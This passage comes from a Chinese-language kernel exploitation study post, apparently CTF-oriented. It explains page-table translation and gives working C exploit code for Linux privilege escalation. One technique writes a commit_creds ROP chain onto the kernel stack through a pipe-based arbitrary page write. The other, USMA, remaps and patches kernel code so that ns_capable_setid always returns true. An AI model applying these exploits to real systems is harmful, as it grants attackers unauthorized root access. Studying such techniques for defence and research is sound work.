   write(pipe_fd[self_4th_pipe_pid][1], &evil_3rd_buf, sizeof(evil_3rd_buf));

   /* write data into dst page */
   write(pipe_fd[self_2nd_pipe_pid][1], src, len);
   puts("[+] Done.\n");
   puts("[*] checking for root...");
   get_root_shell();
```

### 覆写内核栈

覆写内核栈实现rop自然不是什么少见的利用手法,但是这里`arttnba3`大佬找到内核栈的方法还是第一次见

学习一下

> 由于 page 结构体数组与物理内存页一一对应的缘故，我们可以很轻易地在物理地址与 page 结构体地址间进行转换，而在页表当中存放的是物理地址，我们不难想到的是**我们可以通过解析当前进程的页表来获取到内核栈的物理地址，从而获取到内核栈对应的 page**，之后我们可以**直接向内核栈上写 ROP chain 来完成任意代码执行**
>
> 页表的地址可以通过 `mm_struct` 获取， `mm_struct` 地址可以通过 `task_struct` 获取，内核栈地址同样可以通过 `task_struct` 获取，那么这一切其实是水到渠成的事情：

简单来说就是获取栈对应的`page`,然后在页上布置gadget

因为栈上是ret调用gadget,所以绕过了CFI

```c
void privilege_escalation_by_rop(void)
{
    size_t rop[0x1000], idx = 0;

    /* resolving some vaddr */
    pgd_vaddr_resolve();

    /* reading the page table directly to get physical addr of kernel stack*/
    puts("[*] Reading page table...");

    stack_addr_another = vaddr_resolve(pgd_addr, stack_addr);
    stack_addr_another &= (~PAGE_ATTR_NX); /* N/X bit */
    stack_addr_another += page_offset_base;

    printf("\033[32m\033[1m[+] Got another virt addr of kernel stack: \033[0m"
           "0x%lx\n\n", stack_addr_another);

    /* construct the ROP */
    for (int i = 0; i < ((0x1000 - 0x100) / 8); i++) {
        rop[idx++] = RET + kernel_offset;
    }

    rop[idx++] = POP_RDI_RET + kernel_offset;
    rop[idx++] = INIT_CRED + kernel_offset;
    rop[idx++] = COMMIT_CREDS + kernel_offset;
    rop[idx++] = SWAPGS_RESTORE_REGS_AND_RETURN_TO_USERMODE +54 + kernel_offset;
    rop[idx++] = *(size_t*) "arttnba3";
    rop[idx++] = *(size_t*) "arttnba3";
    rop[idx++] = (size_t) get_root_shell;
    rop[idx++] = user_cs;
    rop[idx++] = user_rflags;
    rop[idx++] = user_sp;
    rop[idx++] = user_ss;

    stack_page = direct_map_addr_to_page_addr(stack_addr_another);

    puts("[*] Hijacking current task's stack...");

    sleep(5);

    arbitrary_write_by_pipe((struct page*) (stack_page + 0x40 * 3), rop, 0xff0);
```

虽然`arttnba3`大佬选择自己重新解析stack的地址stack_addr_another,但实际上直接使用stack_addr也是能够成功的

#### 虚拟地址翻译

虽然5级页表也已经挺成熟了,但现在大多数的x86机器依然是4级页表

即`pgd,pud,pmd,pte`,四级页表只使用48位,除去12位的页内偏移,剩下的36位,四级页表平分各9位

kernel pwn中遇到的也主要是四级页表

我们知道cr3寄存器存储的是pgd基址的物理内存地址,每个进程都有自己的页表,在上下文切换时,当前进程的cr3寄存器会被存入`task_struct->mm->pgd`,不过存的并不是物理地址,而是pgd在直接映射区的地址,当然**直接映射区的地址减去`page_offset_base`就是物理内存地址了**

一般来说,一个页表有512个条目,每个条目占8字节,也就是说一个页表刚好占据一个页框,除pgd只有一个页表外,剩下的三级页表可能都会有多个页表

`pgd,pud,pmd`前三级页表条目的组成如下

![](./images/01.webp)

`pte`的页表条目如下

![](./images/02.webp)

PTE 有三个权限位，控制对页的访问。R/W 控制是只读还是读写；U/S 控制用户模式是否可以访问；XD 用来禁止从某些页读指令。

每次访问一个页，MMU 都会设置 A 位，称为引用位。内核可以利用这个引用位实现它的页替换算法。

每次写了一个页后，MMU 都会设置 D 位，称为修改位。修改位告诉内核在替换该页前是否必须写回牺牲页。

内核可以通过调用一条特殊的内核模式指令来清除引用位或修改位

**特别注意:**在`pmd`表中,其页表项可能会置`PS`位,这代表**不存在第四级页表`pte`**,而是将`pmd`表项的物理基地址对应物理内存直接当做一个大页,虚拟地址的后21位当作偏移,此外虽然上图显示是`4M`页,但实际上因为只剩下了21位,所以实际上是`2M`页,在内核页表中页表项物理基址也确实是以`2M`为单位增加的

`大页pmd:(基址增加单位2m)`

```sh
pwndbg> telescope 0xffff9480c0000000+0xa202000+22*8
00:0000│  0xffff9480ca2020b0 ◂— 0x8000000002c000e3
01:0008│  0xffff9480ca2020b8 ◂— 0x2e29063
02:0010│  0xffff9480ca2020c0 ◂— 0x80000000030000e3
03:0018│  0xffff9480ca2020c8 ◂— 0x80000000032000e3
04:0020│  0xffff9480ca2020d0 ◂— 0x80000000034000e3
05:0028│  0xffff9480ca2020d8 ◂— 0x80000000036000e3
06:0030│  0xffff9480ca2020e0 ◂— 0x80000000038000e3
07:0038│  0xffff9480ca2020e8 ◂— 0x8000000003a000e3
```

`4k页pmd:`(基址增加单位4k)

```sh
pwndbg> telescope 0xffff9480c0000000+0x2a4f000+268*8
00:0000│  0xffff9480c2a4f860 ◂— 0x8000000002d70063 /* 'c' */
01:0008│  0xffff9480c2a4f868 ◂— 0x8000000002d71063
02:0010│  0xffff9480c2a4f870 ◂— 0x8000000002d72063
03:0018│  0xffff9480c2a4f878 ◂— 0x8000000002d73063
```

### USMA

解析目标内核代码物理地址paddr

用户mmap映射一段虚拟地址vaddr,然后劫持vaddr的页表的pte表项为paddr

```c
void privilege_escalation_by_usma(void)
{
    #define NS_CAPABLE_SETID 0xffffffff810fd2a0

    char *kcode_map, *kcode_func;
    size_t dst_paddr, dst_vaddr, *rop, idx = 0;

    /* resolving some vaddr */
    pgd_vaddr_resolve();

    kcode_map = mmap((void*) 0x114514000, 0x2000, PROT_READ | PROT_WRITE,
                     MAP_ANONYMOUS | MAP_PRIVATE, -1, 0);
    if (!kcode_map) {
        err_exit("FAILED to create mmap area!");
    }

    /* because of lazy allocation, we need to write it manually */
    for (int i = 0; i < 8; i++) {
        kcode_map[i] = "arttnba3"[i];
        kcode_map[i + 0x1000] = "arttnba3"[i];
    }

    /* overwrite kernel code seg to exec shellcode directly :) */
    dst_vaddr = NS_CAPABLE_SETID + kernel_offset;
    printf("\033[34m\033[1m[*] vaddr of ns_capable_setid is: \033[0m0x%lx\n",
           dst_vaddr);

    dst_paddr = vaddr_resolve_for_3_level(pgd_addr, dst_vaddr);
    dst_paddr += 0x1000 * PTE_ENTRY(dst_vaddr);

    printf("\033[32m\033[1m[+] Got ns_capable_setid's phys addr: \033[0m"
           "0x%lx\n\n", dst_paddr);

    /* remapping to our mmap area */
    vaddr_remapping(pgd_addr, 0x114514000, dst_paddr);
    vaddr_remapping(pgd_addr, 0x114514000 + 0x1000, dst_paddr + 0x1000);

    /* overwrite kernel code segment directly */

    puts("[*] Start overwriting kernel code segment...");

    /**
     * The setresuid() check for user's permission by ns_capable_setid(),
     * so we can just patch it to let it always return true :)
     */
    memset(kcode_map + (NS_CAPABLE_SETID & 0xfff), '\x90', 0x40); /* nop */
    memcpy(kcode_map + (NS_CAPABLE_SETID & 0xfff) + 0x40,
            "\xf3\x0f\x1e\xfa"  /* endbr64 */
            "H\xc7\xc0\x01\x00\x00\x00"  /* mov rax, 1 */
            "\xc3", /* ret */
            12);

    /* get root now :) */
    puts("[*] trigger evil ns_capable_setid() in setresuid()...\n");

    sleep(5);

    setresuid(0, 0, 0);
    get_root_shell();
}
```

`ns_capable_setid`函数用于在setreid时判断是否具有权限

我们劫持其为始终返回`1`,即拥有任意设置id的权限
